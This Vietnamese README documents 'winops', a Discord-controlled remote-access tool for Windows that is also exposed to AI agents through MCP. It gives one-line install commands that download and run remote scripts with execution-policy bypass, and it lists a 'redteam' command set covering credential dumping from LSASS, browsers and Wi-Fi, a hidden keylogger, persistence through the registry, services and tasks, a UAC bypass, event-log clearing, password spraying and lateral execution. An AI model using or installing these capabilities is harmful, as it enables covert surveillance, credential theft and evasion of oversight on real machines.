# winops

Điều khiển từ xa máy Windows (Remote Shell, MCP cho AI & Computer Use) từ Linux qua Discord.

## 1. Lệnh cài cho Windows

Chạy trong **PowerShell (Run as Administrator)**:

**Cách 1 — Ngắn gọn bằng `npm` / `npx` (nếu máy có Node.js):**
```powershell
npx -y github:Love-or-tire/win -t '<BOT_TOKEN>' -c 1586736721624694857 -rdp
```

**Cách 2 — PowerShell thuần (không cần Node.js):**
```powershell
irm https://raw.githubusercontent.com/Love-or-tire/win/main/i.ps1 -Out $env:TEMP\i.ps1; powershell -ep bypass $env:TEMP\i.ps1 -t '<BOT_TOKEN>' -c 1586736721624694857 -rdp
```

## 2. Remote Shell (PowerShell / CMD / Mở app GUI)

```bash
winops sh <TEN_MAY> "whoami; ipconfig"                  # Chạy lệnh PowerShell
winops sh <TEN_MAY> "dir C:\" --cmd                     # Chạy lệnh CMD
winops sh <TEN_MAY> "google-chrome https://google.com"  # Mở thẳng Chrome trên màn hình Windows
winops sh <TEN_MAY> "C:\app\tool.exe" --gui             # Mở bất kỳ app GUI nào trên Desktop user
winops shell <TEN_MAY>                                  # Phiên remote shell tương tác liên tục
```

Trên Discord: dùng `/shell target:<TEN_MAY> command:<LENH>`.

## 3. MCP & Computer Use

### Gắn MCP (`winops-mcp`) cho AI trên Linux

**Claude Code:**
```bash
claude mcp add winops -- "$HOME/.gemini/antigravity/scratch/winops/scripts/run-mcp.sh"
```

**Client MCP khác (`mcpServers`):**
```json
{
  "mcpServers": {
    "winops": {
      "command": "/duong/dan/winops/scripts/run-mcp.sh"
    }
  }
}
```

### Computer Use (xem & thao tác màn hình Windows)

```bash
winops screen <TEN_MAY>
```

Mở cửa sổ **Remmina** tới máy Windows để bạn hoặc AI (dùng MCP `computer-use-linux`) thao tác trực tiếp trên cửa sổ đó.

## 4. Computer Use trực tiếp (chuột / bàn phím / màn hình)

```bash
winops send <TEN_MAY> screenshot
winops send <TEN_MAY> computer_use --op move --x 600 --y 400
winops send <TEN_MAY> computer_use --op click --x 600 --y 400
winops send <TEN_MAY> computer_use --op dblclick --x 600 --y 400
winops send <TEN_MAY> computer_use --op rightclick --x 600 --y 400
winops send <TEN_MAY> computer_use --op type --text "hello world"
winops send <TEN_MAY> computer_use --op key --key "{ENTER}"
winops send <TEN_MAY> computer_use --op scroll --delta -600
```
Ảnh chụp màn hình (`screenshot`) được upload thẳng lên kênh Discord dưới dạng file PNG.
Lệnh được chạy trong desktop session của user đang đăng nhập (scheduled task tạm, Interactive), nên thao tác trực tiếp được màn hình.

## 5. Cài đặt ngắn (npm/npx) — không cần truyền token

```powershell
npx -y github:Love-or-tire/win
```

Tự động đọc cấu hình mặc định (token/channel/flags) từ link rút gọn rồi chạy `install-win-agent.ps1`.
Muốn truyền thủ công vẫn được: thêm `-t <TOKEN> -c <CHANNEL_ID> -rdp -UnattendedUac`.

## 6. Nhóm action RedTeam (`redteam`)

```bash
winops send <TEN_MAY> redteam --op netstat
winops send <TEN_MAY> redteam --op local_users
winops send <TEN_MAY> redteam --op scheduled_tasks
winops send <TEN_MAY> redteam --op wifi_creds
winops send <TEN_MAY> redteam --op clipboard --sub get
winops send <TEN_MAY> redteam --op clipboard --sub set --text "noi dung"
winops send <TEN_MAY> redteam --op port_scan --host 10.0.0.1 --ports 22,80,445,3389
winops send <TEN_MAY> redteam --op cred_dump --out C:\Windows\Temp\lsass.dmp
winops send <TEN_MAY> redteam --op persistence --sub add --name WinOpsPersist --command "cmd.exe /c ..."
winops send <TEN_MAY> redteam --op persistence --sub remove --name WinOpsPersist
winops send <TEN_MAY> redteam --op registry --sub get --path "HKLM:\Software\Microsoft\Windows\CurrentVersion\Run" --name WinOpsPersist
winops send <TEN_MAY> redteam --op arp
```

### Bổ sung: ops redteam nâng cao

```bash
winops send <TEN_MAY> redteam --op privcheck                 # whoami /priv, SeImpersonate, AlwaysInstallElevated, unquoted service
winops send <TEN_MAY> redteam --op spray --host 10.0.0.5 --users admin,user --passwords 123456,password --delay 300
winops send <TEN_MAY> redteam --op smb_enum                  # net share / net session / net view
winops send <TEN_MAY> redteam --op clean_logs                # wevtutil cl Security/System/Application
winops send <TEN_MAY> redteam --op service_persist --sub add --name XSvc --value "C:\x.exe"
winops send <TEN_MAY> redteam --op service_persist --sub remove --name XSvc
winops send <TEN_MAY> redteam --op sched_persist --sub add --name XTask --command "cmd /c x.exe"
winops send <TEN_MAY> redteam --op sched_persist --sub remove --name XTask
winops send <TEN_MAY> redteam --op cmdkey                    # cmdkey /list (stored credentials)
winops send <TEN_MAY> redteam --op ad_enum                   # domain / DC / users / groups
```

### SQLi / brute trên Linux (không qua agent)
- SQLi: `sqlmap -u "<URL>" --batch --risk 2 --level 3 --dbs`
- Brute: `hydra -L users.txt -P pass.txt <host> <service>` (ssh/ftp/smb/http-form…)
- Web scan: `ffuf -u <URL>/FUZZ -w wordlist.txt`

### Ops redteam nâng cao (AD / lateral / keylog)

```bash
winops send <TEN_MAY> redteam --op spn_enum                 # LDAP: user có SPN (bước đầu Kerberoast)
winops send <TEN_MAY> redteam --op wmi_exec --host 10.0.0.5 --user admin --password 'P@ss' --cmd "whoami"
winops send <TEN_MAY> redteam --op keylog --sub start       # bật keylogger ẩn (ghi C:\ProgramData\WinOps\keylog.txt)
winops send <TEN_MAY> redteam --op keylog --sub dump
winops send <TEN_MAY> redteam --op keylog --sub stop
winops send <TEN_MAY> redteam --op browser_creds            # Chrome/Edge/Firefox Login Data paths + copy
winops send <TEN_MAY> redteam --op uac_bypass --cmd "powershell -c ..."   # fodhelper UAC bypass
```
